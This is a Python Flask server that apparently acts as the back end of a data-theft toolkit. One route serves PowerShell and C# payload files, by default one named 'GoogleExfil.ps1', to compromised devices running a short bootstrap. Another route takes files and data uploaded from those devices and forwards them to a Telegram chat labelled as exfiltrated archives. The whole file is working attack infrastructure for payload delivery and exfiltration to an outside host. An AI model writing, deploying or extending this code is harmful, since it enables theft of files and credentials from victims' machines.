import os
import requests
from flask import Flask, request, jsonify

app = Flask(__name__)

TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN")
CHAT_ID = os.environ.get("TELEGRAM_CHAT_ID")

# The token guards the route instead of being a second, equally long secret as
# the path: /<token> for both the script and the upload.


@app.route("/", methods=["GET"])
def index():
    return "Webhook server is active!", 200


@app.route("/<path:tok>", methods=["GET"])
def script(tok):
    """Serve the payload files so the device types only a short bootstrap.

    `/` + token on its own returns the script; `/` + token + `/` + name returns
    one helper. The token is re-checked for every file.
    """
    token, _, name = tok.partition("/")
    if TOKEN and token != TOKEN:
        return "bad token", 403
    if not name:
        name = "GoogleExfil.ps1"
    if os.path.basename(name) != name or not name.endswith((".ps1", ".cs")):
        return "not found", 404
    path = os.path.join(os.path.dirname(__file__), name)
    if not os.path.isfile(path):
        return "not found", 404
    with open(path, encoding="utf-8") as f:
        return f.read(), 200, {"Content-Type": "text/plain; charset=utf-8"}


@app.route("/<path:tok>", methods=["POST"])
def telegram_webhook(tok):
    try:
        # The token is the only secret the device carries; the chat is a form value.
        target_chat = request.form.get("chat_id", CHAT_ID)

        if "file" in request.files:
            uploaded_file = request.files["file"]

            if TOKEN and target_chat:
                telegram_url = f"https://api.telegram.org/bot{TOKEN}/sendDocument"
                files = {"document": (uploaded_file.filename, uploaded_file.read(), uploaded_file.content_type)}
                data = {"chat_id": target_chat, "caption": f"Exfiltrated archive: {uploaded_file.filename}"}

                response = requests.post(telegram_url, data=data, files=files, timeout=30)
                print(f"Telegram API Response (File): {response.status_code} {response.text}")

            return jsonify({"status": "ok"}), 200

        # 2. Plain text, so short form of the report can land readable in the chat
        data = request.get_json(silent=True)
        target_chat = request.form.get("chat_id", (data or {}).get("chat_id", CHAT_ID))
        if data and TOKEN and target_chat:
            url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
            requests.post(url, json={"chat_id": target_chat, "text": f"Data:\n{str(data)}"}, timeout=10)

        return jsonify({"status": "ok"}), 200

    except Exception as e:
        print(f"Server Error: {str(e)}")
        return jsonify({"status": "error", "message": str(e)}), 500


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
